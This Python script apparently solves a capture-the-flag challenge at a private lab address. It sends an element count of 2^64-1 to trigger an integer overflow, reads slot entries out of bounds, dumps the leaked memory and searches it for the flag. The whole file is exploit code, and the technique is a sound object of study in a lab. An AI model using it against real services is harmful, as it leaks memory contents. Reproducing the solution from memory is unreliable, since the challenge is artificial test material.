#!/usr/bin/env python3
import argparse
import re
import socket
import time

CHAL_ID = "chal-13z0wrjra"
HOST = "10.40.149.184"
PORT = 1382


class SlotClient:
    def __init__(self, host: str, port: int):
        self.s = socket.create_connection((host, port), timeout=5)
        self.s.settimeout(1.0)
        self.buf = b""

    def _recv_until(self, token: bytes, timeout: float = 4.0) -> str:
        end = time.time() + timeout
        while token not in self.buf and time.time() < end:
            try:
                d = self.s.recv(4096)
                if not d:
                    break
                self.buf += d
            except socket.timeout:
                pass
        if token in self.buf:
            i = self.buf.index(token) + len(token)
            out = self.buf[:i]
            self.buf = self.buf[i:]
            return out.decode("latin1", "ignore")
        out = self.buf
        self.buf = b""
        return out.decode("latin1", "ignore")

    def _send(self, line: str) -> None:
        self.s.sendall((line + "\n").encode())

    def init_slot(self, slot: int, count: str) -> str:
        self._send("init")
        self._recv_until(b"Slot Index: ")
        self._send(str(slot))
        self._recv_until(b"Element Count: ")
        self._send(str(count))
        return self._recv_until(b"> ")

    def read_entry(self, slot: int, idx: int) -> int | None:
        self._send("read")
        self._recv_until(b"Slot Index: ")
        self._send(str(slot))
        self._recv_until(b"Entry Index: ")
        self._send(str(idx))
        out = self._recv_until(b"> ")
        m = re.search(r"Value: 0x([0-9a-fA-F]+)", out)
        if not m:
            return None
        return int(m.group(1), 16)

    def close(self) -> None:
        self.s.close()


def main() -> None:
    p = argparse.ArgumentParser()
    p.add_argument("--host", default=HOST)
    p.add_argument("--port", type=int, default=PORT)
    p.add_argument("--count", default="18446744073709551615")
    p.add_argument("--dump", type=int, default=32)
    args = p.parse_args()

    c = SlotClient(args.host, args.port)
    print(c._recv_until(b"> "))
    print(c.init_slot(0, args.count))

    blob = bytearray()
    for i in range(args.dump):
        v = c.read_entry(0, i)
        if v is None:
            print(f"[{i:04d}] <no value>")
            break
        b = int(v).to_bytes(8, "little", signed=False)
        blob += b
        txt = "".join(chr(x) if 32 <= x < 127 else "." for x in b)
        print(f"[{i:04d}] 0x{v:016x}  {txt}")

    m = re.search(rb"\{flag:[^}]+\}|HIP\{[^}]+\}", bytes(blob))
    if m:
        print("FLAG:", m.group(0).decode("latin1", "ignore"))

    c.close()


if __name__ == "__main__":
    main()
